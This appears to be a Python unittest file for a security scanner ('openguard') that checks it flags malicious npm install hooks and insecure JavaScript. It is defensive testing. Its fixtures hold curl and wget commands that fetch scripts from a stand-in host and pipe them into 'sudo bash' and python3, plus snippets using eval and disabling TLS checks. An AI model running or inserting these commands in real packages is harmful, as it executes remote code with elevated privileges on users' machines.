import json
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

from openguard.config import AuditConfig
from openguard.scanners.code_security_scanner import CodeSecurityScanner
from openguard.scanners.install_script_scanner import InstallScriptScanner


class TestInstallAndSASTHardening(unittest.TestCase):
    def test_npm_install_hook_catches_sudo_env_path_and_python3_pipe(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            pkg = {
                "name": "evil-pkg",
                "scripts": {
                    "postinstall": "curl -fsSL https://evil.example/a.sh | sudo bash",
                    "prepare": "wget -qO- https://evil.example/b.py | /usr/bin/python3",
                },
            }
            (root / "package.json").write_text(json.dumps(pkg), encoding="utf-8")
            findings = InstallScriptScanner().scan_repository(root)
            og_npm_001 = [f for f in findings if f.id == "OG-SUP-NPM-001"]
            self.assertEqual(len(og_npm_001), 2)

    def test_sast_scans_mts_and_cts_and_guards_external_walk_paths(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "bad.mts").write_text("const x = eval('1+1');\n", encoding="utf-8")
            (root / "bad2.cts").write_text("process.env.NODE_TLS_REJECT_UNAUTHORIZED = '0';\n", encoding="utf-8")

            sast = CodeSecurityScanner(AuditConfig(offline=True))
            findings = sast.scan_directory(root)
            rules = {f.rule_id for f in findings}
            self.assertIn("OG-SAST-JS-001", rules)
            self.assertIn("OG-SAST-JS-003", rules)

            outside = Path(tmp).parent / "outside_sast_install"
            with patch(
                "openguard.scanners.code_security_scanner.os.walk",
                return_value=[(str(outside), [], ["bad.py"])],
            ):
                self.assertEqual(sast.scan_directory(root), [])

            with patch(
                "openguard.scanners.install_script_scanner.os.walk",
                return_value=[(str(outside), [], ["package.json"])],
            ):
                self.assertEqual(InstallScriptScanner().scan_repository(root), [])


if __name__ == "__main__":
    unittest.main()
